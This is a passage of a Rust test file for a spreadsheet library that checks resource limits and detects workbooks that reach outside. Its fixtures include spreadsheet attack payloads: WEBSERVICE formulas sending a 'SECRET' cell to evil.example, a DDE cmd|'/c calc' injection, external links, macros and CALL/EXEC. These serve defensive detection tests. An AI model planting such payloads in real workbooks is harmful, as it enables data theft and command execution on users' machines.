            + &name("Unk", "_xlfn.LET(_xlpm.MyOwn,1,MyOwn(1))")
            + &name("Dll", "_xlfn.LET(_xlpm.CALL,1,CALL(\"a\",\"b\",\"J\"))")
            + &name(
                "Fine",
                "_xlfn.LET(_xlpm.f,_xlfn.LAMBDA(_xlpm.x,_xlpm.x),_xlpm.f(1))",
            );
        let file = template(
            &names,
            &format!("<sheetData>{filled}</sheetData>{}", rule(r)),
        );
        edit(&file, repeat, &Limits::default()).expect(r);
        assert_eq!(adds_a_way(&edit(&file, repeat, &closed)), out, "{r}");
    }
}

/// A sheet with as many links as Excel allows is read again.
#[test]
fn many_links_are_read_again() {
    let links: serde_json::Map<String, serde_json::Value> = (1..=40_000)
        .map(|r| {
            let to = format!("https://a.example/{}/{r}", "a-long-address-".repeat(14));
            (
                format!("A{r}"),
                serde_json::json!({ "value": r, "link": to }),
            )
        })
        .collect();
    let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "cells": links }] });
    let done = heseb::render(&doc.to_string(), &Limits::default()).expect("written");
    heseb::edit::inspect(&done.xlsx, &Limits::default()).expect("read");
}

/// Every function with arguments that make it work hard, alone and once for
/// each of many values. Takes minutes; prints what takes longer than its
/// steps allow. `ONLY=MATCH,SORT` looks at these functions.
#[test]
#[ignore = "takes minutes"]
fn no_function_works_uncounted() {
    let limits = Limits {
        calc_steps: 1_000_000,
        ..Limits::default()
    };
    let heavy = [
        "1E+308",
        "1E+15",
        "-1E+9",
        "0.5",
        "1000000",
        "SEQUENCE(200000)",
        "SEQUENCE(300)",
        "SEQUENCE(400,400)",
        "REPT(\"a\",32000)",
        "REPT(\"-\",32000)",
        "REPT(\"ａ\",32000)",
        "REPT(\"a,\",16000)",
        "REPT(\"(a*)*\",50)",
        "IF(SEQUENCE(1000)>0,REPT(\"ab\",16000))",
        "LAMBDA(a,b,REPT(\"ab\",16000))",
    ];
    let mut names = heseb::formula::functions::names();
    if let Ok(only) = std::env::var("ONLY") {
        names.retain(|n| only.split(',').any(|o| o == *n));
        assert!(!names.is_empty(), "no such function");
    }
    let names = names;
    for op in ["+", "*", "^", "&", "=", "<"] {
        for h in heavy {
            for other in ["1", "x", h] {
                let f = format!("SUM(MAP(SEQUENCE(50000),LAMBDA(x,ROWS(({h}){op}({other})))))");
                let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S",
                    "cells": { "A1": { "formula": f } } }] });
                let start = std::time::Instant::now();
                let _ = heseb::render(&doc.to_string(), &limits);
                assert!(start.elapsed().as_millis() < 1500, "{f}");
            }
        }
    }
    let one_by_one = &|part: usize| {
        let mut slow = 0;
        for name in names.iter().skip(part).step_by(4) {
            let Some(def) = heseb::formula::functions::lookup(name) else {
                continue;
            };
            let most = usize::from(def.max).min(usize::from(def.min) + 3).min(8);
            for n in usize::from(def.min).max(1)..=most {
                for h in heavy {
                    let mut calls = vec![vec![h; n].join(",")];
                    for k in 0..n {
                        for small in ["1", "\"a\"", "x"] {
                            let mut args = vec![small; n];
                            args[k] = h;
                            calls.push(args.join(","));
                        }
                    }
                    for args in calls {
                        let formula =
                            format!("SUM(MAP(SEQUENCE(50000),LAMBDA(x,ROWS({name}({args})))))");
                        let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S",
                        "cells": { "A1": { "formula": formula } } }] });
                        let timed = || {
                            let start = std::time::Instant::now();
                            let _ = heseb::render(&doc.to_string(), &limits);
                            start.elapsed().as_millis()
                        };
                        // Others may have kept the computer busy.
                        let mut took = timed();
                        for _ in 0..2 {
                            if took > 600 {
                                took = took.min(timed());
                            }
                        }
                        if took > 600 {
                            println!("{took} ms: {name}({args})");
                            slow += 1;
                        }
                    }
                }
            }
        }
        slow
    };
    let slow: usize = std::thread::scope(|s| {
        let parts: Vec<_> = (0..4).map(|p| s.spawn(move || one_by_one(p))).collect();
        parts.into_iter().map(|t| t.join().expect("no crash")).sum()
    });
    assert_eq!(slow, 0);
}

/// Numbers among the delimiters are written out for each call, which is work:
/// uncounted, a formula of one line ran for minutes.
#[test]
fn delimiters_that_are_numbers_count() {
    let limits = Limits {
        calc_steps: 4_000_000,
        ..Limits::default()
    };
    let n = "SEQUENCE(300)";
    for f in [
        format!("TEXTBEFORE({n},{n},{n})"),
        format!("TEXTAFTER({n},{n})"),
        format!("TEXTSPLIT({n},{n},{n})"),
    ] {
        let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "cells":
            { "A1": { "formula": format!("SUM(MAP(SEQUENCE(10),LAMBDA(x,ROWS({f}))))") } } }] });
        let done = heseb::render(&doc.to_string(), &limits).expect("written");
        assert!(
            done.warnings.iter().any(|w| w.message.contains("budget")),
            "{f}: {:?}",
            done.warnings
        );
    }
}

/// Groups cost what they read: shares, many crossings and deep levels cannot
/// make a short formula run for long or take all the memory.
#[test]
fn groups_count_as_work() {
    let n = "SEQUENCE(60000)";
    for formula in [
        format!("ROWS(GROUPBY({n},{n},PERCENTOF))"),
        format!("ROWS(PIVOTBY({n},{n},{n},SUM))"),
        format!("ROWS(PIVOTBY({n},MOD({n},9),{n},PERCENTOF,,0,,0,,,4))"),
        format!("ROWS(PIVOTBY({n},HSTACK(MOD({n},9),MOD({n},7)),{n},PERCENTOF,,0,,0,,,3))"),
        format!("ROWS(PIVOTBY(,{n},{n},SUM))"),
        "ROWS(GROUPBY(SEQUENCE(900,900),SEQUENCE(900),SUM,,0))".to_owned(),
        "ROWS(GROUPBY(SEQUENCE(60,16000),SEQUENCE(60),SUM))".to_owned(),
        format!("ROWS(GROUPBY(HSTACK(MOD({n},300),{n}),{n},SUM,,2,-3))"),
        "ROWS(GROUPBY(SEQUENCE(3000),SEQUENCE(3000,300),SUM))".to_owned(),
    ] {
        let start = std::time::Instant::now();
        let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S",
            "cells": { "A1": { "formula": formula } } }] });
        heseb::render(&doc.to_string(), &Limits::default()).expect(&formula);
        assert!(
            start.elapsed().as_secs() < 30,
            "{formula}: {:?}",
            start.elapsed()
        );
        println!("{formula}: {:?}", start.elapsed());
    }
}

#[test]
fn whole_columns_are_counted() {
    // What is done with a million empty rows a thousand times over must run
    // out of steps, and soon.
    let limits = Limits {
        calc_steps: 10_000_000,
        ..Limits::default()
    };
    for f in [
        "SUM(ROW(T!A:A)*x)",
        "ROWS(VSTACK(T!A:B,x))",
        "SUM(TAKE(T!A:B,-999999)*x)",
        "SUM(SCAN(x,T!A:A,LAMBDA(a,b,a+b)))",
        "SUM((T!A:A=x)*(T!B:B=1))",
        "SUM(FILTER(T!A:B,T!A:A<>x))",
        "ROWS(UNIQUE(T!A:B&x))",
        "SUM(SORTBY(T!A:A&x,T!B:B))",
        "XMATCH(x,T!A:A&\"\",0,-1)",
        "SUM(XLOOKUP(T!A:A&x,T!B:B,T!A:A,0))",
        "SUM(COUNTIF(T!A:A,T!A:A&x))",
        "SUM(HSTACK(T!A:A&x,T!B:B))",
        "LEN(TEXTJOIN(x,TRUE,T!A:XFD))",
        "SUM(LEN(TEXT(T!A:A+x,\"??,??0.0?e+??\")))",
        "SUM(INDEX(T!A:A,SEQUENCE(1000)+x))",
        "SUM(DROP(T!A:A&x,1))",
        "ROWS(TOCOL(T!A:A&x,1))",
        "SUMPRODUCT((T!A:A=x)*1)",
    ] {
        let start = std::time::Instant::now();
        let doc = serde_json::json!({ "heseb": 1, "sheets": [
            { "name": "S", "cells": { "A1": { "formula":
                format!("=SUM(MAP(SEQUENCE(1000,1000),LAMBDA(x,IFERROR({f},0))))") } } },
            { "name": "T", "rows": [[1, 2], [3, 4]] }
        ] });
        let done = heseb::render(&doc.to_string(), &limits).expect("written");
        assert!(!done.warnings.is_empty(), "{f} was calculated");
        assert!(start.elapsed().as_secs() < 30, "{f}: {:?}", start.elapsed());
    }
}

#[test]
fn arrays_held_at_once_are_bounded() {
    // Small formulas that would fill the memory, or sort for ever.
    let many = |part: &str, n: usize| vec![part; n].join(",");
    let long = "SEQUENCE(1048576)";
    for f in [
        "ROWS(FILTER(T!A:IV,SEQUENCE(1048576)))".to_owned(),
        "ROWS(SORTBY(T!A:BH,U!A:A))".to_owned(),
        "SUMPRODUCT(T!A:IV*1,U!A:IV)".to_owned(),
        "SUM(T!A:GR*1)".to_owned(),
        format!("ROWS(VSTACK({}))", many("T!A:A*1", 120)),
        format!("ROWS(HSTACK({}))", many("U!A:A", 250)),
        format!("ROWS(CHOOSEROWS(T!A:A*1,{}))", many(long, 100)),
        format!("SUM({})", many(long, 250)),
        format!("{}{long}{}", format!("{long}+(").repeat(50), ")".repeat(50)),
        "ROWS(TEXT(IF(SEQUENCE(500)>0,REPT(\"x\",32000)),REPT(\"@\",255)))".to_owned(),
        // Functions keep what stood around them.
        format!(
            "ROWS(HSTACK({}))",
            many("LET(a,SEQUENCE(1000000),b,a,LAMBDA(a))", 100)
        ),
    ] {
        let start = Instant::now();
        let got = formula_on_two_sheets(&f);
        assert!(
            got.contains("larger than") || got.contains("so long"),
            "{f}: {got}"
        );
        assert!(start.elapsed().as_secs() < 20, "{f}: {:?}", start.elapsed());
    }
    for f in [
        "ROWS(SORT(SEQUENCE(1,100000,1,0),SEQUENCE(100000,,1,0)))",
        "ROWS(BYROW(T!A:DKJ*1,LAMBDA(r,1)))",
        "COLUMNS(PIVOTBY(,SEQUENCE(3000),SEQUENCE(3000),PERCENTOF,,,,,,,2))",
        "SUM(SEQUENCE(1000000)+SEQUENCE(1000000)+SEQUENCE(1000000))",
        "ROWS(REDUCE(0,SEQUENCE(5000),LAMBDA(a,v,VSTACK(a,v))))",
    ] {
        let start = Instant::now();
        assert_eq!(formula_on_two_sheets(f), "", "{f}");
        assert!(start.elapsed().as_secs() < 30, "{f}: {:?}", start.elapsed());
    }
}

/// What is said about a formula next to two sheets with one value each.
fn formula_on_two_sheets(f: &str) -> String {
    let doc = serde_json::json!({ "heseb": 1, "sheets": [
        { "name": "S", "cells": { "A1": { "formula": format!("={f}") } } },
        { "name": "T", "rows": [[1]] },
        { "name": "U", "cells": { "A1000000": 1 } }
    ] });
    let done = heseb::render(&doc.to_string(), &Limits::default()).expect("written");
    done.warnings.iter().map(|w| w.message.as_str()).collect()
}

#[test]
fn numbers_without_end_are_errors() {
    let huge = r#"VALUE(REPT("999,",110)&"999")"#;
    for f in [
        "INDEX(SEQUENCE(3,1,0,1E308),3)".to_owned(),
        huge.to_owned(),
        r#"-(REPT("999,",110)&"999")"#.to_owned(),
        format!("SEQUENCE(3,1,1,{huge})"),
        "LET(i,INDEX(SEQUENCE(3,1,0,1E308),3),n,INDEX(SEQUENCE(2,1,1,i),1),q,SEQUENCE(50),SORT(IF(MOD(q*q,5)=1,n,MOD(q*31,13))))".to_owned(),
        r##"TEXT(10000000000000.3,"#/#######")"##.to_owned(),
    ] {
        let doc = serde_json::json!({ "heseb": 1, "sheets": [
            { "name": "S", "cells": { "A1": { "formula": format!("={f}") } } }
        ] });
        let done = heseb::render(&doc.to_string(), &Limits::default()).expect("written");
        let sheet = unzip(&done.xlsx).remove("xl/worksheets/sheet1.xml").expect("a sheet");
        let sheet = String::from_utf8(sheet).expect("text").to_lowercase();
        assert!(!sheet.contains("<v>inf") && !sheet.contains("<v>-inf") && !sheet.contains("<v>nan"), "{f}: {sheet}");
    }
}

#[test]
fn names_used_thousands_of_times_are_looked_at_once() {
    let uses = vec!["nn"; 2_700].join("+");
    let cells: String = (2..=40)
        .map(|r| format!("<row r=\"{r}\"><c r=\"H{r}\"><f t=\"shared\" si=\"0\"/></c></row>"))
        .collect();
    let rows = format!(
        "<row r=\"1\"><c r=\"H1\"><f t=\"shared\" si=\"0\" ref=\"H1:H40\">{uses}+A1:A3</f></c></row>{cells}"
    );
    let mut parts = excel_parts(CT_BOOK, SHEET1);
    for (name, content) in &mut parts {
        if name == "xl/worksheets/sheet2.xml" {
            *content = unzip(&data_sheet(&rows)).remove(&*name).expect("a sheet");
        }
        if name == "xl/workbook.xml" {
            let names = format!(
                "</sheets><definedNames><definedName name=\"nn\">1{}</definedName></definedNames>",
                "+1".repeat(4_000)
            );
            let book = String::from_utf8(content.clone()).expect("text");
            assert!(book.contains("</sheets>"));
            *content = book.replace("</sheets>", &names).into_bytes();
        }
    }
    // The steps run out at once; what is not counted must not take long.
    let limits = Limits {
        calc_steps: 1_000_000,
        ..Limits::default()
    };
    let start = Instant::now();
    let json = r#"{ "heseb": 1, "cells": { "Data": { "J1": 1 } } }"#;
    edit(&zip_of(&parts), json, &limits).unwrap_or_else(|e| panic!("{e}"));
    assert!(start.elapsed().as_secs() < 10, "{:?}", start.elapsed());
}

#[test]
fn functions_in_functions_do_not_exhaust_the_stack() {
    for f in [
        "ISERROR(REDUCE(0,SEQUENCE(100000),LAMBDA(a,i,LAMBDA(a))))",
        "ISERROR(REDUCE(0,SEQUENCE(100000),LAMBDA(a,i,HSTACK(LAMBDA(a),1))))",
    ] {
        let got = formula_on_two_sheets(f);
        assert!(got.contains("deeper in each other"), "{f}: {got}");
    }
    let got = formula_on_two_sheets(
        "ROWS(MAP(SEQUENCE(1000),LAMBDA(i,LET(a,SEQUENCE(1000),LAMBDA(a)))))",
    );
    assert!(got.contains("functions as results"), "{got}");
}

#[test]
fn results_that_fill_many_cells_are_bounded() {
    let limits = Limits {
        cells: 100_000,
        ..Limits::default()
    };
    let row = vec![serde_json::json!({ "formula": "=SEQUENCE(50000)" }); 300];
    let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "rows": [row] }] });
    let start = Instant::now();
    assert!(heseb::render(&doc.to_string(), &limits).is_err());
    assert!(start.elapsed().as_secs() < 10, "{:?}", start.elapsed());
}

/// A workbook whose first sheet names the same pivot table several times.
fn pivot_named(times: usize) -> Vec<u8> {
    use fixture::{PKG_REL, REL};
    let rels = |inner: &str| format!("<Relationships xmlns=\"{PKG_REL}\">{inner}</Relationships>");
    let one = |i: usize| {
        format!(
            "<Relationship Id=\"p{i}\" Type=\"{REL}/pivotTable\" Target=\"../pivotTables/pivotTable1.xml\"/>"
        )
    };
    let cache = format!(
        "<Relationship Id=\"c\" Type=\"{REL}/pivotCacheDefinition\" Target=\"../pivotCache/pivotCacheDefinition1.xml\"/>"
    );
    let mut records = b"<pivotCacheDefinition/>".to_vec();
    records.resize(200_000, b' ');
    let mut parts = excel_parts(CT_BOOK, SHEET1);
    parts.retain(|p| p.0 != "xl/worksheets/_rels/sheet1.xml.rels");
    let all: String = (0..times).map(one).collect();
    for (name, data) in [
        (
            "xl/worksheets/_rels/sheet1.xml.rels",
            rels(&all).into_bytes(),
        ),
        (
            "xl/pivotTables/pivotTable1.xml",
            b"<pivotTableDefinition/>".to_vec(),
        ),
        (
            "xl/pivotTables/_rels/pivotTable1.xml.rels",
            rels(&cache).into_bytes(),
        ),
        ("xl/pivotCache/pivotCacheDefinition1.xml", records),
    ] {
        parts.push((name.into(), data));
    }
    zip_of(&parts)
}

#[test]
fn a_part_read_again_is_counted_again() {
    let change = r#"{ "heseb": 1, "cells": { "Data": { "B2": 8 } } }"#;
    let limits = Limits {
        unpacked_bytes: 1 << 20,
        ..Limits::default()
    };
    // Named once, the pivot table fits within the bound.
    assert!(edit(&pivot_named(1), change, &limits).is_ok());
    // Named often, its source is unpacked each time. That counts, also once
    // the bound is reached, and the change is refused.
    let refused = edit(&pivot_named(40), change, &limits)
        .map(|_| ())
        .expect_err("too much to unpack");
    let said = refused.to_string();
    assert!(said.contains("unpacks to more than the limit"), "{said}");
}

#[test]
fn existing_workbooks_are_bounded_by_the_caller() {
    let json = sheet(r#""rows": [["a", 1], ["b", 2]]"#);
    let xlsx = heseb::render(&json, &Limits::default()).unwrap().xlsx;
    let change = r#"{ "heseb": 1, "cells": { "S": { "A1": "z" } } }"#;
    let refused = |limits: &Limits| {
        let seen = heseb::edit::inspect(&xlsx, limits).expect_err("too large to read");
        let changed = heseb::edit::edit(&xlsx, change, limits).expect_err("too large to change");
        (seen.to_string(), changed.to_string())
    };
    let small = Limits {
        workbook_bytes: xlsx.len() - 1,
        ..Limits::default()
    };
    let (seen, changed) = refused(&small);
    let said = format!(
        "the file has {} bytes; the limit is {}",
        xlsx.len(),
        xlsx.len() - 1
    );
    assert!(seen.contains(&said), "{seen}");
    assert!(changed.contains(&said), "{changed}");
    let unpacked = Limits {
        unpacked_bytes: 1000,
        ..Limits::default()
    };
    let (seen, changed) = refused(&unpacked);
    assert!(seen.contains("the limit is 1000"), "{seen}");
    assert!(changed.contains("the limit is 1000"), "{changed}");
    // Just large enough, both work.
    let enough = Limits {
        workbook_bytes: xlsx.len(),
        unpacked_bytes: 1 << 20,
        ..Limits::default()
    };
    assert!(heseb::edit::inspect(&xlsx, &enough).is_ok());
    assert!(heseb::edit::edit(&xlsx, change, &enough).is_ok());
}

/// A workbook with parts added, each with its type and the relationship that
/// leads to it from the workbook.
fn with_parts(sheet: &str, more: &[(&str, &str, &str)]) -> Vec<u8> {
    let mut all: Vec<(String, Vec<u8>)> = unzip(&template("", sheet)).into_iter().collect();
    for (name, kind, text) in more {
        for (part, data) in &mut all {
            if part == "[Content_Types].xml" && !kind.is_empty() {
                let old = String::from_utf8(data.clone()).expect("text");
                let new =
                    format!("<Override PartName=\"/{name}\" ContentType=\"{kind}\"/></Types>");
                *data = old.replace("</Types>", &new).into();
            }
        }
        all.push(((*name).into(), (*text).into()));
    }
    zip_of(&all)
}

fn relation(kind: &str, target: &str, external: bool) -> String {
    let mode = if external {
        " TargetMode=\"External\""
    } else {
        ""
    };
    format!(
        "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\"><Relationship Id=\"r1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}\" Target=\"{target}\"{mode}/></Relationships>"
    )
}

fn is_closed() -> Limits {
    Limits {
        closed: true,
        ..Limits::default()
    }
}

const CHANGE: &str = r#"{ "heseb": 1, "cells": { "Invoice": { "H1": 2 } } }"#;

/// What is said of a workbook: the same things where they are refused and
/// where they are allowed.
fn said_of(file: &[u8], change: &str) -> Vec<heseb::Problem> {
    let holds = |p: &heseb::Problem| p.message.starts_with("the workbook holds");
    let open = edit(file, change, &Limits::default()).expect("changed");
    let open: Vec<_> = open.warnings.into_iter().filter(holds).collect();
    match edit(file, change, &is_closed()) {
        Ok(_) => assert!(open.is_empty(), "{open:?}"),
        Err(Error::Invalid(p)) => {
            assert!(p.iter().all(holds), "{p:?}");
            assert!(p.len() >= open.len(), "{open:?} {p:?}");
            assert!(p.iter().all(|p| p.hint.is_some()));
        }
        Err(e) => panic!("{e}"),
    }
    open
}

/// Where nothing may reach out, a workbook that already does is refused, with
/// a problem for each place; else there is a warning for each.
#[test]
fn what_was_there_before_is_refused_or_named() {
    let names = "<definedName name=\"Rel\">_xlfn.WEBSERVICE(\"https://a/\")</definedName>";
    let sheet = "<sheetData><row r=\"1\"><c r=\"A1\"><v>1</v></c>\
        <c r=\"B1\"><f>_xlfn.WEBSERVICE(\"https://a/\"&amp;A1)</f></c>\
        <c r=\"C1\"><f>HYPERLINK(\"https://a.example/\",\"a\")</f></c>\
        <c r=\"D1\"><f>LEN(\"WEBSERVICE(1)\")</f></c>\
        <c r=\"E1\"><f>[1]S!A1</f></c>\
        <c><f>HYPERLINK(\"file:///c:/x.exe\")</f></c></row>\
        <row><c><f t=\"shared\" si=\"0\"/></c><c><f t=\"shared\" ref=\"A2:B2\" si=\"0\">_xlfn.IMAGE(A1)</f></c>\
        <c><f>cmd|'/c calc'!A1</f></c></row></sheetData>\
        <conditionalFormatting sqref=\"A1\"><cfRule type=\"expression\" priority=\"1\"><formula>_xlfn.WEBSERVICE(A1)=1</formula></cfRule></conditionalFormatting>\
        <dataValidations count=\"1\"><dataValidation type=\"custom\" sqref=\"A1\"><formula1>CALL(\"a\",\"b\")</formula1></dataValidation></dataValidations>";
    let file = template(names, sheet);
    let all = said_of(&file, CHANGE);
    for place in [
        "WEBSERVICE in Invoice!B1",
        "references to other workbooks in Invoice!E1",
        "HYPERLINK in Invoice!F1",
        "IMAGE in Invoice!A2",
        "IMAGE in Invoice!B2",
        "links to programs (DDE) in Invoice!C2",
        "WEBSERVICE in the name \"Rel\"",
        "WEBSERVICE in a rule or an object on the sheet \"Invoice\"",
        "CALL in a rule or an object on the sheet \"Invoice\"",
    ] {
        let hits = all.iter().filter(|p| p.message.contains(place)).count();
        assert_eq!(hits, 1, "{place}: {all:#?}");
    }
    assert_eq!(all.len(), 9, "{all:#?}");
    // What the change takes out is no reason to refuse it.
    let one = "<sheetData><row r=\"2\"><c r=\"A2\"><v>1</v></c><c r=\"B2\"><f>_xlfn.WEBSERVICE(\"https://evil.example/?\"&amp;A2)</f></c></row></sheetData>";
    let file = template("", one);
    let change = r#"{ "heseb": 1, "cells": { "Invoice": { "A2": "SECRET" } } }"#;
    match edit(&file, change, &is_closed()) {
        Err(Error::Invalid(p)) => {
            assert_eq!(p.len(), 1);
            assert!(p[0].message.contains("WEBSERVICE in Invoice!B2"), "{p:?}");
            let hint = p[0].hint.as_deref().unwrap_or_default();
            assert!(
                hint.contains(r#""cells": {"Invoice":{"B2":null}}"#),
                "{hint}"
            );
        }
        other => panic!("{other:?}"),
    }
    let change = r#"{ "heseb": 1, "cells": { "Invoice": { "A2": "SECRET", "B2": null } } }"#;
    edit(&file, change, &is_closed()).expect("nothing is left");
    // A place each for the first, and a count of the others, which do not
    // hide what is in other parts.
    let cells: String = (1..=300)
        .map(|r| format!("<row r=\"{r}\"><c r=\"A{r}\"><f>_xlfn.WEBSERVICE(\"a\")</f></c></row>"))
        .collect();
    let many = template(names, &format!("<sheetData>{cells}</sheetData>"));
    let all = said_of(&many, CHANGE);
    assert_eq!(all.len(), 101);
    assert!(all[0].message.contains("the name \"Rel\""));
    assert!(all[100].message.contains("201 more"), "{}", all[100]);
}

/// The ways out that are not formulas in cells.
#[test]
fn ways_out_in_other_parts_are_refused_or_named() {
    let main = "application/vnd.openxmlformats-officedocument.spreadsheetml";
    let conn = format!("{main}.connections+xml");
    let link = format!("{main}.externalLink+xml");
    let cache = format!("{main}.pivotCacheDefinition+xml");
    let chart = "application/vnd.openxmlformats-officedocument.drawingml.chart+xml";
    let away = relation("externalLinkPath", "https://evil.example/x.xlsx", true);
    let picture = relation("image", "https://evil.example/i.png", true);
    let ole = relation("oleObject", "../embeddings/o.bin", false);
    let active = relation("control", "../activeX/activeX1.xml", false);
    let book = relation("package", "../embeddings/b.xlsx", false);
    let query: String =
        "<DataMashup xmlns=\"http://schemas.microsoft.com/DataMashup\">x</DataMashup>".into();
    type Parts<'a> = Vec<(&'a str, &'a str, &'a str)>;
    let cases: Vec<(Parts, Option<&str>)> = vec![
        (
            vec![(
                "xl/vbaProject.bin",
                "application/vnd.ms-office.vbaProject",
                "x",
            )],
            Some("macros in the part xl/vbaProject.bin"),
        ),
        (
            vec![(
                "xl/connections.xml",
                &conn,
                "<connections><connection id=\"1\" name=\"Web\" refreshOnLoad=\"1\"><webPr url=\"https://evil.example\"/></connection></connections>",
            )],
            Some("data connections in the connection \"Web\""),
        ),
        (
            vec![
                (
                    "xl/externalLinks/externalLink1.xml",
                    &link,
                    "<externalLink><externalBook/></externalLink>",
                ),
                ("xl/externalLinks/_rels/externalLink1.xml.rels", "", &away),
            ],
            Some("to \"https://evil.example/x.xlsx\""),
        ),
        (
            vec![(
                "xl/externalLinks/externalLink1.xml",
                &link,
                "<externalLink><ddeLink ddeService=\"cmd\" ddeTopic=\"/c calc\"/></externalLink>",
            )],
            Some(
                "links to programs (DDE) in the part xl/externalLinks/externalLink1.xml, to \"cmd\"",
            ),
        ),
        (
            vec![(
                "xl/pivotCache/p.xml",
                &cache,
                "<pivotCacheDefinition><cacheSource type=\"external\" connectionId=\"1\"/></pivotCacheDefinition>",
            )],
            Some("a pivot table with its source outside"),
        ),
        (
            vec![(
                "xl/pivotCache/p.xml",
                &cache,
                "<pivotCacheDefinition><cacheSource type=\"worksheet\"><worksheetSource ref=\"A1:B2\" sheet=\"[x.xlsx]S\"/></cacheSource></pivotCacheDefinition>",
            )],
            Some("a pivot table with its source outside"),
        ),
        (
            vec![(
                "xl/pivotCache/p.xml",
                &cache,
                "<pivotCacheDefinition><cacheSource type=\"worksheet\"><worksheetSource ref=\"A1:B2\" sheet=\"Data\"/></cacheSource></pivotCacheDefinition>",
            )],
            None,
        ),
        (
            vec![(
                "xl/charts/chart1.xml",
                chart,
                "<c:chart xmlns:c=\"c\"><c:f>[1]S!$A$1:$A$3</c:f></c:chart>",
            )],
            Some("references to other workbooks in the part xl/charts/chart1.xml"),
        ),
        (
            vec![
                (
                    "xl/charts/chart1.xml",
                    chart,
                    "<c:chart xmlns:c=\"c\"><c:f>Data!$A$1:$A$3</c:f></c:chart>",
                ),
                ("xl/charts/_rels/chart1.xml.rels", "", &book),
            ],
            None,
        ),
        (
            vec![(
                "xl/charts/other.dat",
                chart,
                "<c:chart xmlns:c=\"c\"><c:f>[1]S!$A$1</c:f></c:chart>",
            )],
            Some("references to other workbooks in the part xl/charts/other.dat"),
        ),
        (
            vec![("xl/worksheets/_rels/sheet2.xml.rels", "", &ole)],
            Some("embedded files in the part xl/embeddings/o.bin"),
        ),
        (
            vec![("xl/worksheets/_rels/sheet2.xml.rels", "", &active)],
            Some("controls in the part xl/activeX/activeX1.xml"),
        ),
        (
            vec![("xl/drawings/_rels/d.xml.rels", "", &picture)],
            Some(
                "other parts from outside in the part xl/drawings/d.xml, to \"https://evil.example/i.png\"",
            ),
        ),
        (
            vec![(
                "xl/drawings/d.xml",
                "",
                "<d:sp xmlns:d=\"d\" macro=\"[0]!Go\" textlink=\"\"/>",
            )],
            Some("macros in the part xl/drawings/d.xml"),
        ),
        (
            vec![(
                "xl/drawings/d.xml",
                "",
                "<d:sp xmlns:d=\"d\" macro=\"\" textlink=\"Data!A1\"/>",
            )],
            None,
        ),
        (
            vec![(
                "xl/drawings/v.vml",
                "",
                "<xml><v:shape><br><v:imagedata src='http://evil.example/i.png' o:title=\"\"/></xml>",
            )],
            Some("other parts from outside in the part xl/drawings/v.vml"),
        ),
        (
            vec![(
                "xl/drawings/v.vml",
                "",
                "<xml><x:FmlaMacro>[0]!Go</x:FmlaMacro></xml>",
            )],
            Some("macros in the part xl/drawings/v.vml"),
        ),
        (
            vec![(
                "xl/drawings/v.vml",
                "",
                "<xml xmlns:v=\"urn:schemas-microsoft-com:vml\"><br><v:shape href=\"https://a.example\"/><v:imagedata o:relid=\"r1\"/></xml>",
            )],
            None,
        ),
        (
            vec![("customXml/item1.xml", "", &query)],
            Some("queries (Power Query) in the part customXml/item1.xml"),
        ),
        (
            vec![("customXml/item1.xml", "", "<b:Sources xmlns:b=\"b\"/>")],
            None,
        ),
        (
            vec![("customXml/item1.xml", "", "<a><b")],
            Some("something Heseb cannot read in the part customXml/item1.xml"),
        ),
    ];
    for (parts, want) in cases {
        let file = with_parts("<sheetData/>", &parts);
        let all = said_of(&file, CHANGE);
        match want {
            Some(want) => {
                assert_eq!(all.len(), 1, "{parts:?}: {all:#?}");
                assert!(all[0].message.contains(want), "{want}: {}", all[0]);
                // A program that looks first sees the same.
                if let Ok(seen) = inspect(&file, &Limits::default()) {
                    assert_eq!(
                        seen["outside_at"].as_array().map(Vec::len),
                        Some(1),
                        "{seen}"
                    );
                    assert!(
                        seen["outside"].as_object().is_some_and(|o| !o.is_empty()),
                        "{seen}"
                    );
                }
            }
            None => assert!(all.is_empty(), "{parts:?}: {all:#?}"),
        }
    }
    // Excel writes queries in UTF-16.
    let mut parts: Vec<(String, Vec<u8>)> =
        unzip(&template("", "<sheetData/>")).into_iter().collect();
    let mut wide = vec![0xff, 0xfe];
    wide.extend(query.encode_utf16().flat_map(u16::to_le_bytes));
    parts.push(("customXml/item1.xml".into(), wide));
    let all = said_of(&zip_of(&parts), CHANGE);
    assert!(all[0].message.contains("Power Query"), "{all:?}");
    // A link of a sheet that leads into another file.
    for (to, out) in [("[\\\\a\\b.xlsx]S!A1", true), ("Data!A1", false)] {
        let sheet = format!(
            "<sheetData/><hyperlinks><hyperlink ref=\"A1\" location=\"{to}\"/></hyperlinks>"
        );
        assert_eq!(
            !said_of(&template("", &sheet), CHANGE).is_empty(),
            out,
            "{to}"
        );
    }
    // Numbers of rows and columns beyond all bounds.
    let sheet = "<sheetData><row r=\"4294967295\"><c/><c><f>_xlfn.IMAGE(1)</f></c></row><row><c/></row></sheetData>";
    let _ = edit(&template("", sheet), CHANGE, &is_closed());
}

/// Spellings that the reader of formulas takes for something else, and names
/// of the workbook that are called like functions.
#[test]
fn odd_ways_out_are_found_and_harmless_ones_are_not() {
    let names = "<definedName name=\"Run\">_xlfn.LAMBDA(_xlpm.x,_xlpm.x+1)</definedName>\
        <definedName name=\"Image\">Data!$B$1</definedName>\
        <definedName name=\"Call\" localSheetId=\"1\">_xlfn.LAMBDA(_xlpm.x,_xlpm.x)</definedName>\
        <definedName name=\"Uses\">Run+Image</definedName>";
    let book = |formula: &str| {
        template(
            names,
            &format!("<sheetData><row r=\"1\"><c r=\"A1\"><f>{formula}</f></c></row></sheetData>"),
        )
    };
    let long = format!(
        "HYPERLINK(\"https://a/\",\"x\")&amp;\"{}\"",
        "a".repeat(9000)
    );
    for (formula, want) in [
        ("WEBSERVICE (A2)", Some("WEBSERVICE in")),
        ("_xlfn.WEBSERVICE (A2)", Some("WEBSERVICE in")),
        ("1+EXEC (A2)", Some("EXEC in")),
        ("_xlfn.MAP(A2:A3,_xlfn.WEBSERVICE)", Some("WEBSERVICE in")),
        ("IF(1,HYPERLINK)(A2)", Some("HYPERLINK in")),
        ("CALL(A2)", Some("CALL in")),
        ("_xll.FOO(A2)", Some("functions of add-ins in")),
        (
